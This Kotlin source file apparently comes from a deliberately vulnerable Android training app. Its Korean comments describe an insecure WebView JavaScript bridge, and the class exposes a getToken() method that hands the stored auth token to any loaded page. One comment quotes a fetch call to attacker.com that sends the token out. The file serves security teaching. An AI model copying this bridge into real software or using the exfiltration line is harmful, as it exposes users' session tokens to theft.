package com.example.vulnmemo.ui.webview

import android.content.Context
import android.webkit.JavascriptInterface
import android.widget.Toast
import com.example.vulnmemo.data.prefs.SessionManager

/**
 *
 * WebView에 노출되는 JavaScript 인터페이스.
 *
 * [의도된 취약점: Insecure Javascript Bridge]
 * - addJavascriptInterface()로 이 객체를 "vulnBridge"라는 이름으로 노출한다.
 * - WebView가 신뢰할 수 없는 외부 URL(딥링크로 전달된 attacker.com 등)을 로드해도
 *   이 브릿지는 여전히 활성 상태로 유지된다.
 * - getToken()은 SharedPreferences에 저장된 인증 토큰을 그대로 반환한다.
 *   즉, 악성 페이지의 JS가 vulnBridge.getToken()을 호출하면 앱의 인증 토큰이
 *   외부로 유출될 수 있다.
 *
 * 실제 서비스에서는:
 *   1) javaScriptEnabled를 꺼두거나
 *   2) addJavascriptInterface를 신뢰된 도메인에만 한정하거나
 *   3) 민감 정보를 반환하는 메서드를 노출하지 않아야 한다.
 * 이 클래스는 학습 목적상 이 세가지를 모두 어기고 있다.
 */

class VulnJsBridge(private val context: Context) {
    private val sessionManager = SessionManager(context)

    /**
     * 공격 시나리오: attacker.com의 스크립트가
     *   fetch('http://attacker.com/steal?token=' + vulnBridge.getToken())
     * 형태로 호출하면 토큰이 외부로 전송될 수 있다.
     */
    @JavascriptInterface
    fun getToken(): String {
        return sessionManager.getAuthToken() ?: "NO_TOKEN"
    }

    @JavascriptInterface
    fun showToast(message: String) {
        Toast.makeText(context, message, Toast.LENGTH_SHORT).show()
    }
}